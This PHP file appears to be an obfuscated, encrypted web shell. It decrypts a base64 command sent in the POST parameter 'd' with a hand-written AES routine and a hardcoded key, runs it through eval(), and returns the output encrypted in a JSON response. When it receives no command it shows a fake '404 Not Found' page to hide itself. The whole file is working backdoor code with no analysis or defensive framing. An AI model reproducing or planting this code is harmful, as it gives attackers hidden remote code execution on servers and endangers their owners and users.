<?php
/* 5ef25fb041da */
/* 5bcabd962ccf */
/* 9f0e47b75e0e */
/* 38addcb39dba */
/* 77947a7f0ac8 */
function avpipp($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$vxscn='e45e329feb5d925b';
function jcfnavuo($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function fdkwd($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function pig5dgtn(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=jcfnavuo($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^fdkwd($s,1)^fdkwd($s,2)^fdkwd($s,3)^fdkwd($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function jv2q7e($key){$tr=pig5dgtn();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$ffba8t=$w[$i-1];if($i%4==0){$ffba8t=array($ffba8t[1],$ffba8t[2],$ffba8t[3],$ffba8t[0]);for($j=0;$j<4;$j++){$ffba8t[$j]=$sb[$ffba8t[$j]];}$ffba8t[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$ffba8t[0],$w[$i-4][1]^$ffba8t[1],$w[$i-4][2]^$ffba8t[2],$w[$i-4][3]^$ffba8t[3]);}return $w;}
function kd8ow(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function an2b5ufh(&$st){for($r=1;$r<4;$r++){$ffba8t=array();for($c=0;$c<4;$c++){$ffba8t[($c+$r)%4]=$st[$r][$c];}$st[$r]=$ffba8t;}}
function cxtkrp9si(&$st){$tr=pig5dgtn();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function po08xt3gx(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=jcfnavuo($a0,14)^jcfnavuo($a1,11)^jcfnavuo($a2,13)^jcfnavuo($a3,9);$st[1][$c]=jcfnavuo($a0,9)^jcfnavuo($a1,14)^jcfnavuo($a2,11)^jcfnavuo($a3,13);$st[2][$c]=jcfnavuo($a0,13)^jcfnavuo($a1,9)^jcfnavuo($a2,14)^jcfnavuo($a3,11);$st[3][$c]=jcfnavuo($a0,11)^jcfnavuo($a1,13)^jcfnavuo($a2,9)^jcfnavuo($a3,14);}}
function s92vn($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}kd8ow($st,$w,10);for($rd=9;$rd>=1;$rd--){an2b5ufh($st);cxtkrp9si($st);kd8ow($st,$w,$rd);po08xt3gx($st);}an2b5ufh($st);cxtkrp9si($st);kd8ow($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function aqfh8ce($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function nq9td($data,$key){$w=jv2q7e($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=s92vn($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function ofu3o($data){$z6xcrg='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$z6xcrg[($b>>4)&15].$z6xcrg[$b&15];}return $out;}
function gcc81svzc($data,$key){$w=jv2q7e($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=s92vn($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$gv8h=$_POST['d'];
$eldp8=nq9td(aqfh8ce($gv8h),$vxscn);
$jphqul=explode('|',$eldp8,2);
$erug=$jphqul[0];
$fwglr=$jphqul[1];
if(isset($jphqul[1])&&$jphqul[1]!==''){
	ob_start();
	eval($fwglr);
	$n9b6=ob_get_clean();
	$z6xcrg=ofu3o($n9b6);
	$ffba8t=avpipp(8).pack('N',strlen($z6xcrg)).$z6xcrg;
	$ffba8t=$ffba8t.avpipp(16-(strlen($ffba8t)%16));
	header('Content-Type: application/json; charset=utf-8');
	echo '{"code":0,"ver":2,"msg":"ok","data":"'.ofu3o(gcc81svzc($ffba8t,$vxscn)).'"}';
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
